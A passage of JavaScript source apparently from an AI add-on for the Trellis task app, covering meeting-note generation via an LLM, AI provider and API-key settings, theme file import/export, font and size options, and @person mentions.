      const r = await askJSON(`Turn this meeting transcript into meeting notes. Reply with only JSON: {"notes": string (Markdown: a "## Meeting notes" heading, a short summary, key decisions as bullets), "items": [{"title": string, "due": string|null}]}. Action items start with a verb, under 90 characters; due dates only when stated (YYYY-MM-DD; today is ${typeof today === "function" ? today() : ""}).\n\nTranscript:\n"""\n${tx.slice(0, 12000)}\n"""`);
      const notes = String((r && r.notes) || "").trim(); const items = ((r && r.items) || []).filter(x => x && x.title).map(x => ({ title: String(x.title).slice(0, 200), due: /^\d{4}-\d{2}-\d{2}$/.test(x.due || "") ? x.due : null }));
      if (notes) { const x = S.tasks[t.id]; x.notes = insertText(x.notes || "", { sel: null }, notes); saveTask(x); }
      WS.items = items; WS.busy = false; WS.action = "items"; renderWriter();
      if (notes) toast(IT("meetDone", "Meeting notes added to the notes"));
      if (typeof renderDrawer === "function") renderDrawer();
    } catch (e) { WS.busy = false; WS.error = errText(e); WS.action = null; renderWriter(); }
    if (el.isConnected) el.disabled = false;
  };

  /* ======================================================================
     6. SETTINGS → AI: status and the web provider
     ====================================================================== */
  const AIS = { msg: "" };
  function aiSettingsHTML() {
    const st = status(); const c = cfg();
    let h = `<p class="afa-st ${st.ok ? "ok" : ""}" role="status"><strong>${esc(IT("stLabel", "AI assistant"))}:</strong> ${esc(st.ok ? st.label : IT("unavailable", "AI unavailable"))}${st.ok ? "" : ` · ${esc(st.why)}`}</p>`;
    h += `<p class="muted afa-small">${esc(IT("aiWhere", "AI writer: the AI button on any note (or Ctrl+J, or /ai at the start of a line). AI chat is in the sidebar under Extras; search results offer an AI overview."))}</p>`;
    if (!webAllowed()) return h;
    const def = defOf(c);
    h += `<label class="switch"><input type="checkbox" data-act-change="afa-cfg" data-k="enabled" ${c.enabled ? "checked" : ""}><span>${esc(IT("useOwn", "Use my own AI provider"))}<div class="sub">${esc(IT("useOwnSub", "For the web app and self-hosted Trellis. Notes, tasks and questions you send go to this provider, only when you use an AI action."))}</div></span></label>`;
    if (c.enabled) {
      h += `<div class="fl-grid"><label>${esc(IT("provider", "Provider"))}<select class="ctl" data-act-change="afa-cfg" data-k="provider"><option value="anthropic" ${c.provider !== "openai" && c.provider !== "gemini" ? "selected" : ""}>Anthropic</option><option value="openai" ${c.provider === "openai" ? "selected" : ""}>${esc(IT("openaiCompat", "OpenAI-compatible (OpenAI, Ollama, LM Studio, OpenRouter…)"))}</option><option value="gemini" ${c.provider === "gemini" ? "selected" : ""}>Google Gemini</option></select></label>
        <label>${esc(IT("baseUrl", "Endpoint address"))}<input class="ctl" type="url" data-act-change="afa-cfg" data-k="baseUrl" value="${esc(c.baseUrl)}" placeholder="${esc(def.baseUrl)}"></label>
        <label>${esc(IT("model", "Model"))}<span class="hstack w9a-model"><input class="ctl" data-act-change="afa-cfg" data-k="model" value="${esc(c.model)}" placeholder="${esc(def.model || "model name")}" list="w9aModelList"><button type="button" class="btn sm" data-act="w9a-models" title="${esc(LX("w9a.modelsTip", "Ask the endpoint which models it offers"))}">${esc(LX("w9a.models", "Load models"))}</button></span>${AIS.models && AIS.models.length ? `<datalist id="w9aModelList">${AIS.models.map(m => `<option value="${esc(m)}">`).join("")}</datalist><select class="ctl" data-act-change="afa-cfg" data-k="model" aria-label="${esc(LX("w9a.pickModel", "Pick a model"))}"><option value="">${esc(LX("w9a.pickModelN", "{count, plural, one {# model available} other {# models available}}", { count: AIS.models.length }))}</option>${AIS.models.map(m => `<option value="${esc(m)}" ${c.model === m ? "selected" : ""}>${esc(m)}</option>`).join("")}</select>` : ""}</label>
        <label>${esc(LX("w9a.timeout", "Request timeout"))}<select class="ctl" data-act-change="afa-cfg" data-k="timeout">${[30, 60, 120, 300].map(n => `<option value="${n}" ${+c.timeout === n ? "selected" : ""}>${esc(LX("w9a.seconds", "{n} seconds", { n }))}</option>`).join("")}</select></label>
        <label>${esc(LX("w9a.effort", "Reasoning effort (thinking)"))}<select class="ctl" data-act-change="afa-cfg" data-k="effort">${[["", LX("w9a.effDef", "Provider default")], ["low", LX("w9a.effLow", "Low")], ["medium", LX("w9a.effMed", "Medium")], ["high", LX("w9a.effHigh", "High")]].map(([v, l]) => `<option value="${v}" ${(c.effort || "") === v ? "selected" : ""}>${esc(l)}</option>`).join("")}</select></label>
        <label>${esc(IT("apiKey", "API key"))}<input class="ctl" type="password" autocomplete="off" id="afaKey" data-act-change="afa-key" placeholder="${esc(KS.has ? IT("keySaved", "Saved on this device (encrypted)") : IT("keyPh", "Paste your key"))}"></label></div>
        <label class="w9a-extra">${esc(LX("w9a.extra", "Extra request parameters (JSON)"))}<textarea class="ctl" rows="2" data-act-change="w9a-extra" placeholder='{"temperature": 0.2}' spellcheck="false">${esc(c.extra || "")}</textarea><span class="muted afa-small">${esc(AIS.extraErr || LX("w9a.extraSub", "Added to every chat request, for example a temperature or a provider option. Leave empty for none."))}</span></label>
        <p class="muted afa-small">${esc(IT("keyNote", "Your key is encrypted on this device and never synced or included in backups. Leave it empty for local servers that need none."))}${KS.has ? ` <button type="button" class="btn sm" data-act="afa-key-clear">${esc(IT("keyClear", "Remove key"))}</button>` : ""}</p>`;
      if (c.provider === "openai") h += `<label class="switch"><input type="checkbox" data-act-change="afa-cfg" data-k="images" ${c.images ? "checked" : ""}><span>${esc(IT("imgOn", "This endpoint can generate images"))}<div class="sub">${esc(IT("imgSub", "Shows Generate image in the AI writer. Transcribing recordings uses the same endpoint's speech to text."))}</div></span></label>${c.images ? `<label>${esc(IT("imgModel", "Image model"))}<input class="ctl" data-act-change="afa-cfg" data-k="imageModel" value="${esc(c.imageModel)}" placeholder="gpt-image-1" style="max-width:240px"></label>` : ""}`;
      h += `<div class="hstack"><button type="button" class="btn sm" data-act="afa-test">${esc(IT("test", "Test connection"))}</button><span class="muted afa-small" id="afaTestMsg">${esc(AIS.msg)}</span></div>`;
    }
    return h;
  }
  SETTINGS_SECTIONS.push({ id: "afa-ai", title: () => IT("setTitle", "AI provider"), html: aiSettingsHTML }); cat("afa-ai", "ai");
  ACT["afa-cfg"] = el => { const k = el.dataset.k; if (k === "model" && el.tagName === "SELECT" && !el.value) return; if (k === "provider") AIS.models = null; setCfg({ [k]: el.type === "checkbox" ? el.checked : k === "timeout" ? +el.value : el.value.trim() }); AIS.msg = ""; refreshSet(); };
  ACT["w9a-extra"] = el => { const v = el.value.trim(); let o = null; try { o = v ? JSON.parse(v) : {}; } catch (e) {} if (!o || typeof o !== "object" || Array.isArray(o)) { AIS.extraErr = LX("w9a.extraBad", "That isn't a JSON object (names and values in curly brackets). Nothing was saved."); refreshSet(); return; } AIS.extraErr = ""; setCfg({ extra: v }); refreshSet(); };
  ACT["w9a-models"] = async () => { AIS.msg = IT("thinking", "Thinking…"); const m = $1("#afaTestMsg"); if (m) m.textContent = AIS.msg; try { AIS.models = await listModels(); AIS.msg = AIS.models.length ? "" : LX("w9a.noModels", "The endpoint listed no models. Type the model name."); } catch (e) { AIS.models = null; AIS.msg = errText(e); } refreshSet(); };
  ACT["afa-key"] = async el => { const v = el.value; el.value = ""; const how = await KS.set(v); AIS.msg = how === "memory" ? IT("keyMem", "Key kept for this session only: this browser can't store it encrypted.") : how === "cleared" ? "" : IT("keyOk", "Key saved (encrypted on this device)."); applyWeb(); refreshSet(); };
  ACT["afa-key-clear"] = async () => { await KS.set(""); AIS.msg = ""; refreshSet(); };
  ACT["afa-test"] = async () => { const m = $1("#afaTestMsg"); if (m) m.textContent = IT("thinking", "Thinking…"); try { const r = await ask("Reply with the single word OK."); AIS.msg = /ok/i.test(r) ? IT("testOk", "Working") : IT("testOdd", "Got a reply: {text}", { text: r.slice(0, 60) }); } catch (e) { AIS.msg = errText(e); } const m2 = $1("#afaTestMsg"); if (m2) m2.textContent = AIS.msg; };

  /* ======================================================================
     7. THEME FILES, FONT FAMILY, TEXT SIZE (per device)
     ====================================================================== */
  const TOKENS = ["bg", "surface", "surface-2", "line", "fg", "muted", "accent", "accent-ink", "accent-soft", "p1", "p2", "p3", "p4", "warn", "ok"];
  const COLOR_RE = /^(#[0-9a-f]{3,8}|(rgb|hsl)a?\(\s*[-\d.%\s,/deg]+\))$/i;
  const FONTS = { theme: null, system: 'system-ui, -apple-system, "Segoe UI", Roboto, sans-serif', serif: 'Georgia, "Iowan Old Style", "Times New Roman", serif', rounded: '"SF Pro Rounded", "Nunito", "Quicksand", system-ui, sans-serif', mono: 'ui-monospace, "SF Mono", Menlo, Consolas, monospace', readable: 'Verdana, "Atkinson Hyperlegible", Tahoma, sans-serif' };
  const SCALES = [85, 90, 100, 110, 120, 135];
  const lp = (k, d) => (typeof lpGet === "function" ? lpGet(k, d) : d);
  function applyLook() {
    let el = document.getElementById("afaLook"); if (!el) { el = document.createElement("style"); el.id = "afaLook"; document.head.appendChild(el); }
    const th = lp("afaTheme", null); const ff = FONTS[lp("afaFont", "theme")] || null; const sc = +lp("afaScale", 100) || 100;
    const vars = o => Object.entries(o || {}).filter(([k, v]) => TOKENS.includes(k) && COLOR_RE.test(String(v).trim())).map(([k, v]) => `--${k}:${String(v).trim()}`).join(";");
    let css = "";
    if (th && th.colors) {
      if (th.colors.light) css += `:root{${vars(th.colors.light)}}`;
      if (th.colors.dark) { const d = vars(th.colors.dark); css += `@media (prefers-color-scheme: dark){:root:not([data-theme="light"]){${d}}}:root[data-theme="dark"]{${d}}`; }
      if (th.colors.light && !th.colors.dark) css += `:root[data-theme="dark"]{${vars(th.colors.light)}}`;
    }
    if (ff) css += `:root{--f-body:${ff};--f-display:${ff}}body,input,textarea,select,button{font-family:${ff}}`;
    if (sc !== 100) css += `html{zoom:${sc / 100}}`;
    el.textContent = css;
    document.documentElement.dataset.afaFont = lp("afaFont", "theme");
  }
  function currentColors() { const cs = getComputedStyle(document.documentElement); const o = {}; TOKENS.forEach(k => { const v = cs.getPropertyValue("--" + k).trim(); if (v && COLOR_RE.test(v)) o[k] = v; }); return o; }
  function themeJSON() {
    const mode = lp("theme", "system"); const dark = document.documentElement.dataset.theme === "dark" || (mode === "system" && W.matchMedia && W.matchMedia("(prefers-color-scheme: dark)").matches);
    const th = lp("afaTheme", null);
    const colors = Object.assign({}, th && th.colors ? th.colors : {}); colors[dark ? "dark" : "light"] = currentColors();
    return { format: "trellis-theme", version: 1, name: (th && th.name) || "My Trellis theme", mode, palette: lp("palette", "") || "", accent: lp("accent", "green"), listTint: !!lp("listTint", false), font: { family: lp("afaFont", "theme"), scale: +lp("afaScale", 100) || 100 }, colors };
  }
  /** Validate and apply a theme object. Returns {ok, error?, name?}. */
  function importTheme(o) {
    if (!o || typeof o !== "object" || o.format !== "trellis-theme") return { ok: false, error: IT("thBad", "This isn't a Trellis theme file.") };
    const colors = {}; ["light", "dark"].forEach(m => { const c = o.colors && o.colors[m]; if (c && typeof c === "object") { const ok = {}; Object.entries(c).forEach(([k, v]) => { if (TOKENS.includes(k) && COLOR_RE.test(String(v).trim())) ok[k] = String(v).trim(); }); if (Object.keys(ok).length) colors[m] = ok; } });
    const name = String(o.name || "Imported theme").slice(0, 60);
    if (["system", "light", "dark"].includes(o.mode) && ACT["set-theme"]) ACT["set-theme"]({ dataset: { v: o.mode }, value: "" });
    if (typeof o.palette === "string" && ACT["set-palette"] && /^[\w-]{0,20}$/.test(o.palette)) ACT["set-palette"]({ dataset: { v: o.palette } });
    if (typeof o.accent === "string" && typeof ACCENTS === "object" && o.accent in ACCENTS && typeof lpSet === "function") { lpSet("accent", o.accent === "green" ? null : o.accent); lpSet("listTint", o.listTint ? true : null); if (typeof applyAccent === "function") applyAccent(); }
    if (o.font && typeof lpSet === "function") { if (o.font.family in FONTS) lpSet("afaFont", o.font.family === "theme" ? null : o.font.family); if (SCALES.includes(+o.font.scale)) lpSet("afaScale", +o.font.scale === 100 ? null : +o.font.scale); }
    lpSet("afaTheme", Object.keys(colors).length ? { name, colors } : null);
    applyLook(); return { ok: true, name };
  }
  function saveFile(name, text, type) {
    if (typeof CAP !== "undefined" && CAP.downloads && CAP.downloads.save) { Promise.resolve(CAP.downloads.save({ filename: name, data: text, mimeType: type })).then(() => toast(IT("savedF", "Saved {name}", { name })), () => toast(IT("notSaved", "The file wasn't saved."))); return; }
    try { const a = document.createElement("a"); a.href = URL.createObjectURL(new Blob([text], { type })); a.download = name; document.body.appendChild(a); a.click(); setTimeout(() => { URL.revokeObjectURL(a.href); a.remove(); }, 1500); toast(IT("savedF", "Saved {name}", { name })); }
    catch (e) { toast(IT("notSaved", "The file wasn't saved.")); }
  }
  T.saveFile = saveFile;
  function lookHTML() {
    const ff = lp("afaFont", "theme"), sc = +lp("afaScale", 100) || 100, th = lp("afaTheme", null);
    const FL = { theme: IT("fTheme", "Theme default"), system: IT("fSystem", "System"), serif: IT("fSerif", "Serif"), rounded: IT("fRounded", "Rounded"), mono: IT("fMono", "Monospace"), readable: IT("fReadable", "Extra readable") };
    return `<div class="fl-grid"><label>${esc(IT("font", "Font family"))}<select class="ctl" data-act-change="afa-font">${Object.keys(FONTS).map(k => `<option value="${k}" ${ff === k ? "selected" : ""}>${esc(FL[k])}</option>`).join("")}</select></label>
      <label>${esc(IT("size", "Text size"))}<select class="ctl" data-act-change="afa-scale">${SCALES.map(s => `<option value="${s}" ${sc === s ? "selected" : ""}>${s}%</option>`).join("")}</select></label></div>
      <p class="muted afa-small">${esc(IT("sizeSub", "Text size scales the whole interface on this device."))}</p>
      <div class="hstack afa-theme-btns"><button type="button" class="btn sm" data-act="afa-theme-export">${esc(IT("thExport", "Export theme (JSON)"))}</button><label class="btn sm" style="cursor:pointer">${esc(IT("thImport", "Import theme…"))}<input type="file" hidden accept=".json,application/json" data-act-change="afa-theme-import"></label>${th ? `<button type="button" class="btn sm" data-act="afa-theme-clear">${esc(IT("thClear", "Remove “{name}”", { name: th.name }))}</button>` : ""}</div>`;
  }
  SETTINGS_SECTIONS.push({ id: "afa-look", title: () => IT("lookTitle", "Font and theme file"), html: lookHTML }); cat("afa-look", "appearance");
  /* Customise theme: a colour picker per theme token for light and dark (the theme file's colours), live, with a reset. */
  const hex = v => { v = String(v || "").trim(); if (/^#[0-9a-f]{6}$/i.test(v)) return v; if (/^#[0-9a-f]{3}$/i.test(v)) return "#" + v.slice(1).split("").map(c => c + c).join(""); const m = /^rgba?\((\d+),\s*(\d+),\s*(\d+)/.exec(v); return m ? "#" + [m[1], m[2], m[3]].map(n => (+n).toString(16).padStart(2, "0")).join("") : "#888888"; };
  function customHTML() {
    const th = lp("afaTheme", null) || {}; const cur = currentColors(); const dark = document.documentElement.dataset.theme === "dark" || (lp("theme", "system") === "system" && W.matchMedia && W.matchMedia("(prefers-color-scheme: dark)").matches);
    const col = m => TOKENS.map(k => { const v = (th.colors && th.colors[m] && th.colors[m][k]) || (m === (dark ? "dark" : "light") ? cur[k] : ""); return `<label class="afa-cc"><input type="color" data-act-change="afa-cc" data-m="${m}" data-k="${esc(k)}" value="${esc(hex(v))}"><code>--${esc(k)}</code></label>`; }).join("");
    return `<p class="muted">${esc(IT("ccSub", "Pick a colour for each part of the theme. Changes show at once and travel with an exported theme file."))}</p><h4>${esc(LX("settings.themeLight", "Light"))}</h4><div class="afa-ccs">${col("light")}</div><h4>${esc(LX("settings.themeDark", "Dark"))}</h4><div class="afa-ccs">${col("dark")}</div><div class="row-btns"><button type="button" class="btn sm" data-act="afa-cc-reset">${esc(IT("ccReset", "Reset colours"))}</button></div>`;
  }
  SETTINGS_SECTIONS.push({ id: "afa-custom", title: () => IT("ccTitle", "Customise theme"), html: customHTML }); cat("afa-custom", "appearance");
  ACT["afa-cc"] = el => { const th = Object.assign({ name: IT("ccName", "My colours") }, lp("afaTheme", null) || {}); const colors = Object.assign({}, th.colors || {}); colors[el.dataset.m] = Object.assign({}, colors[el.dataset.m] || {}, { [el.dataset.k]: el.value }); lpSet("afaTheme", Object.assign(th, { colors })); applyLook(); };
  ACT["afa-cc-reset"] = () => { lpSet("afaTheme", null); applyLook(); renderBody(); };
  ACT["afa-font"] = el => { lpSet("afaFont", el.value === "theme" ? null : el.value); applyLook(); };
  ACT["afa-scale"] = el => { lpSet("afaScale", +el.value === 100 ? null : +el.value); applyLook(); };
  ACT["afa-theme-export"] = () => { const o = themeJSON(); saveFile((o.name.replace(/[^\w-]+/g, "-").replace(/^-|-$/g, "").toLowerCase() || "theme") + ".trellis-theme.json", JSON.stringify(o, null, 2), "application/json"); };
  ACT["afa-theme-import"] = el => {
    const f = el.files && el.files[0]; el.value = ""; if (!f) return;
    const r = new FileReader(); r.onload = () => { let o = null; try { o = JSON.parse(r.result); } catch (e) {} const res = importTheme(o); toast(res.ok ? IT("thDone", "Theme “{name}” applied", { name: res.name }) : res.error); refreshSet(); }; r.readAsText(f);
  };
  ACT["afa-theme-clear"] = () => { lpSet("afaTheme", null); applyLook(); refreshSet(); };
  applyLook();

  /* ======================================================================
     8. @PERSON MENTIONS
     ====================================================================== */
  const people = () => (S.settings.people || []).map(p => p.name).filter(Boolean);
  const mentionsIn = text => (typeof W5B !== "undefined" && W5B.mentionsIn ? W5B.mentionsIn(text || "", people()) : people().filter(n => new RegExp("(^|[^\\p{L}\\p{N}])@" + n.replace(/[.*+?^${}()|[\]\\]/g, "\\$&") + "(?![\\p{L}\\p{N}])", "iu").test(text || "")));
  /** [{task, person, where: "notes"|"comment", at}] newest first. */
  function allMentions() {
    const out = [];
    liveAll().forEach(t => {
      mentionsIn(t.notes).forEach(p => out.push({ task: t, person: p, where: "notes", at: t.updatedAt || t.createdAt || 0 }));
      (t.comments || []).forEach(c => (c.mentions || mentionsIn(c.text)).forEach(p => out.push({ task: t, person: p, where: "comment", at: c.at || 0, text: c.text })));
    });
    return out.sort((a, b) => b.at - a.at);
  }
  ROUTES.push(r => r === "mentions" ? { kind: "afa-mentions", title: IT("menTitle", "Mentions"), sub: IT("menSub", "Tasks whose notes or comments mention someone with @name."), noQuickAdd: true } : null);
  BODY["afa-mentions"] = () => {
    const sel = S.ui.afaMen || ""; const list = allMentions().filter(m => !sel || m.person === sel);
    const ps = [...new Set(allMentions().map(m => m.person))];
    return `<div class="filters"><button type="button" class="chip btnchip ${sel ? "" : "on"}" data-act="afa-men" data-v="">${esc(IT("menAll", "Everyone"))}</button>${ps.map(p => `<button type="button" class="chip btnchip ${sel === p ? "on" : ""}" data-act="afa-men" data-v="${esc(p)}">@${esc(p)}</button>`).join("")}</div>
      ${list.length ? `<div class="list afa-men-list">${list.map(m => `<div class="row" data-act="open" data-id="${esc(m.task.id)}"><span class="chip">@${esc(m.person)}</span><span class="row-title">${esc(m.task.title)}</span><span class="muted afa-small">${esc(m.where === "comment" ? IT("inComment", "in a comment") : IT("inNotes", "in the notes"))} · ${esc(new Date(m.at).toLocaleDateString())}</span></div>`).join("")}</div>` : (typeof emptyHTML === "function" ? emptyHTML("people", IT("menNone", "No mentions yet"), IT("menNoneSub", "Type @ and a name in a task's notes or comments.")) : "")}`;
  };
  ACT["afa-men"] = (el, e, c) => { S.ui.afaMen = c.v; renderBody(); };
  NAV_EXTRA.push({ group: "extras", route: "mentions", label: IT("menTitle", "Mentions"), icon: "people", count: () => "" });
  /* "@" in the notes suggests known people */
  const MP = { el: null, q: "", names: [] };
  const closePick = () => { const p = $1("#afaMenPick"); if (p) p.remove(); MP.names = []; };
  function mentionQuery(ta) { const m = /(^|[\s(])@([\p{L}\p{N}][\p{L}\p{N} .'-]{0,24})?$/u.exec(ta.value.slice(0, ta.selectionStart)); return m ? (m[2] || "") : null; }
  document.addEventListener("input", e => {
    const ta = e.target; if (!ta || ta.id !== "d-notes") return;
    const q = mentionQuery(ta); if (q == null) return closePick();
    const names = people().filter(n => n.toLowerCase().startsWith(q.toLowerCase()) && n.toLowerCase() !== q.toLowerCase()).slice(0, 6);
    if (!names.length) return closePick();
    MP.el = ta; MP.q = q; MP.names = names; let p = $1("#afaMenPick");
    if (!p) { p = document.createElement("div"); p.id = "afaMenPick"; p.className = "afa-pick"; p.setAttribute("role", "listbox"); ta.insertAdjacentElement("afterend", p); }
    p.innerHTML = names.map((n, i) => `<button type="button" role="option" class="${i ? "" : "on"}" data-act="afa-mention" data-v="${esc(n)}">@${esc(n)}</button>`).join("");
  });
  function pickMention(name) {
    const ta = MP.el || $1("#d-notes"); if (!ta) return; const c = ta.selectionStart; const start = c - MP.q.length;
    ta.value = ta.value.slice(0, start) + name + " " + ta.value.slice(c); ta.selectionStart = ta.selectionEnd = start + name.length + 1; closePick();
    const t = S.tasks[S.openId]; if (t) { t.notes = ta.value; saveTaskSoon(t); } ta.focus();
  }
  ACT["afa-mention"] = (el, e, c) => pickMention(c.v);
  document.addEventListener("keydown", e => {
    if (!MP.names.length || !e.target || e.target.id !== "d-notes" || !$1("#afaMenPick")) return;
    if (e.key === "Escape") { e.preventDefault(); e.stopPropagation(); closePick(); }
    else if ((e.key === "Enter" || e.key === "Tab") && !e.shiftKey) { e.preventDefault(); e.stopPropagation(); pickMention(MP.names[0]); }
  }, true);

  /* ---------- styles ---------- */
  addStyle(`
  .afa-ccs{display:flex;flex-wrap:wrap;gap:6px 12px;margin-bottom:8px}.afa-cc{display:inline-flex;gap:6px;align-items:center;font-size:12px}.afa-cc input[type=color]{width:34px;height:26px;padding:0;border:1px solid var(--line);border-radius:6px;background:none}
.afa-btn{text-transform:none;letter-spacing:0;gap:4px}
.afa-writer{max-width:640px}
.afa-ask{display:flex;gap:6px;margin:6px 0 10px}.afa-ask .ctl{flex:1;min-width:0}
.afa-acts{display:flex;flex-wrap:wrap;gap:6px;align-items:center}.afa-acts .btn.on{border-color:var(--accent);color:var(--accent)}
.afa-pair{display:inline-flex;gap:4px;align-items:center}.afa-pair .ctl{width:auto;max-width:150px;padding:4px 6px;font-size:12px}
.afa-res{margin-top:12px;border-top:1px solid var(--line);padding-top:10px}
.afa-out{width:100%;min-height:150px;font-family:var(--f-body);font-size:13px;resize:vertical}
.afa-items{max-height:260px;overflow:auto;margin:6px 0}
.afa-img{max-width:100%;border-radius:8px;border:1px solid var(--line)}
.afa-err{color:var(--p1);font-size:13px;margin:8px 0}
.afa-busy{font-size:13px;margin:8px 0}
.afa-off{display:flex;flex-wrap:wrap;gap:6px 10px;align-items:center;border:1px dashed var(--line);border-radius:10px;padding:8px 10px;margin:8px 0;font-size:13px;background:var(--surface-2)}
.afa-small{font-size:12px;margin:0}
.afa-st{margin:0;font-size:13px}.afa-st.ok strong{color:var(--ok)}
.afa-chat{display:flex;flex-direction:column;gap:10px;max-width:820px}
.afa-src{flex-wrap:wrap}
.afa-chat-log{display:flex;flex-direction:column;gap:8px;max-height:60vh;overflow:auto}
.afa-msg{padding:8px 12px;border-radius:12px;max-width:92%;overflow-wrap:anywhere;font-size:14px}
.afa-msg.user{align-self:flex-end;background:var(--accent-soft);white-space:pre-wrap}
.afa-msg.assistant{align-self:flex-start;background:var(--surface);border:1px solid var(--line)}
.afa-msg p{margin:4px 0}
.afa-cite{font-size:11px;padding:1px 6px;margin:0 2px;vertical-align:1px}
.afa-chat-form{display:flex;flex-direction:column;gap:6px}.afa-chat-form textarea{width:100%;resize:vertical}
.afa-ov{margin:0 0 10px;padding:10px 12px;display:flex;flex-direction:column;gap:6px}
.afa-ov-h{display:flex;align-items:center;gap:6px;font-weight:600;font-size:13px}.afa-ov-h .icon-btn{margin-left:auto}
.afa-ov-t{font-size:14px;overflow-wrap:anywhere}.afa-ov-t p{margin:4px 0}
.afa-meet summary{cursor:pointer}.afa-meet .afa-tx{width:100%;margin:6px 0;resize:vertical}
.afa-tx-btns{flex-wrap:wrap;gap:6px}
.afa-field{display:inline-block;max-width:100%;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;vertical-align:bottom}
.afa-fedit{display:flex;flex-direction:column;gap:6px}.afa-fedit .afa-field{white-space:normal}
.afa-pick{display:flex;flex-wrap:wrap;gap:4px;margin:4px 0}.afa-pick button{border:1px solid var(--line);background:var(--surface);color:var(--fg);border-radius:999px;padding:2px 10px;font-size:12px;cursor:pointer}.afa-pick button.on{border-color:var(--accent);color:var(--accent)}
.afa-men-list .row{gap:8px;flex-wrap:wrap}
.afa-theme-btns{flex-wrap:wrap;gap:6px}
`);

  /* ---------- boot ---------- */
  applyWeb();
  if (isHost()) Promise.resolve(W.claude.use("sample")).then(() => { try { headKey = null; } catch (e) {} if (S.openId && typeof renderDrawer === "function") renderDrawer(); }, () => {}); // eslint-disable-line no-global-assign
  const late = () => { registerProps(); registerSlash(); applyWeb(); };
  late(); setTimeout(late, 0); W.addEventListener("load", late);

  const api = { status, ask, askJSON, openWriter, createItems, retrieve, contextBlock, importTheme, themeJSON, applyLook, registerProps, mentionsIn, allMentions, keyStore: KS, cfg, setCfg, test: T, promptFor, generateImage, transcribe, listModels, chat: { st: CH, send: chatSend, render: renderChat } /* w10a: saved chats and answer actions (js/wave10-ai.js) */ };
  W.AFA = api;
  return api;
})();
if (typeof module !== "undefined") module.exports = AFA;
